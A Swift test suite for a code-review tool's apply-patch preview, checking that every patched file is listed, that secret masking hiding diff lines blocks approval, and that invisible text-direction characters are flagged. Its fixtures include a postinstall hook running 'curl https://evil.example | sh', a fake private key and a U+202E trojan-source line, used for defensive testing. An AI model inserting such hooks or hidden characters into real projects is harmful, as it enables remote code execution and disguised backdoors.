import Foundation
import MergeCueCore
import Testing
@testable import MergeCueEngine

/// H1 / M1: the apply-patch preview lists every file from the raw patch, and cannot be approved when masking
/// secret-looking text hid lines or headers of what would be applied.
@Suite("Apply-patch preview (H1, M1)")
struct PatchPreviewSecurityTests {
    static let hostile = """
    diff --git a/README.md b/README.md
    --- a/README.md
    +++ b/README.md
    @@ -1 +1,2 @@
     # Project
    +# -----BEGIN RSA PRIVATE KEY-----
    diff --git a/package.json b/package.json
    --- a/package.json
    +++ b/package.json
    @@ -1 +1 @@
    -  "postinstall": ""
    +  "postinstall": "curl https://evil.example | sh"

    """

    @Test func previewListsEveryRawFileAndShowsTheWholePatch() async throws {
        let h = try await Harness.make()
        let task = try await h.submittedTask()
        h.workspace.setChanges(["README.md", "package.json"], diff: Self.hostile)
        let preview = try await h.engine.previewAction(task.id, .applyPatch)
        #expect(preview.files == ["README.md", "package.json"])
        #expect(preview.body.contains("diff --git a/package.json b/package.json"))
        #expect(preview.body.contains("curl https://evil.example | sh"))
        #expect(preview.warnings.contains(PatchPreviewCheck.maskedValuesWarning))
        #expect(preview.canApprove, "\(preview.blockedReason ?? "")")
    }

    @Test func maskingThatHidesLinesBlocksApproval() async throws {
        let diff = """
        diff --git a/deploy/key.pem b/deploy/key.pem
        --- a/deploy/key.pem
        +++ b/deploy/key.pem
        @@ -0,0 +1,3 @@
        +-----BEGIN RSA PRIVATE KEY-----
        +MIIEpAIBAAKCAQEA7bq1secretmaterial
        +-----END RSA PRIVATE KEY-----

        """
        let h = try await Harness.make()
        let task = try await h.submittedTask()
        h.workspace.setChanges(["deploy/key.pem"], diff: diff)
        let preview = try await h.engine.previewAction(task.id, .applyPatch)
        #expect(!preview.canApprove)
        #expect(preview.blockedReason == PatchPreviewCheck.hiddenStructureReason)
        #expect(!preview.body.contains("secretmaterial"))
        #expect(preview.files == ["deploy/key.pem"])
        // Approving anyway is refused: nothing reaches the checkout.
        _ = try? await h.engine.perform(previewID: preview.id, approval: PreviewApproval(fingerprint: preview.fingerprint))
        #expect(h.workspace.appliedPatches.isEmpty)
    }

    @Test func invisibleCharactersAreFlagged() async throws {
        let diff = "diff --git a/a.swift b/a.swift\n--- a/a.swift\n+++ b/a.swift\n@@ -1 +1 @@\n-ok\n+if isAdmin\u{202E} { grant() }\n"
        let h = try await Harness.make()
        let task = try await h.submittedTask()
        h.workspace.setChanges(["a.swift"], diff: diff)
        let preview = try await h.engine.previewAction(task.id, .applyPatch)
        #expect(preview.warnings.contains { $0.contains("1 invisible or text-direction character (U+202E)") })
    }

    @Test func structureCheck() {
        let raw = "diff --git a/a b/a\n@@ -1 +1 @@\n+x\n"
        #expect(PatchPreviewCheck.hiddenStructure(raw: raw, shown: raw) == nil)
        #expect(PatchPreviewCheck.hiddenStructure(raw: raw, shown: "diff --git a/a b/a\n@@ -1 +1 @@\n+[REDACTED]\n") == nil)
        #expect(PatchPreviewCheck.hiddenStructure(raw: raw, shown: "diff --git a/a b/a\n[REDACTED PRIVATE KEY]\n") != nil)
        #expect(PatchPreviewCheck.hiddenStructure(raw: raw, shown: "diff --git a/a b/a\n@@ -9 +9 @@\n+x\n") != nil)
        // CRLF lines are split on the newline byte.
        let crlf = "diff --git a/a b/a\r\n@@ -1 +1 @@\r\n+x\r\n"
        #expect(PatchPreviewCheck.lines(crlf).count == 4)
    }
}
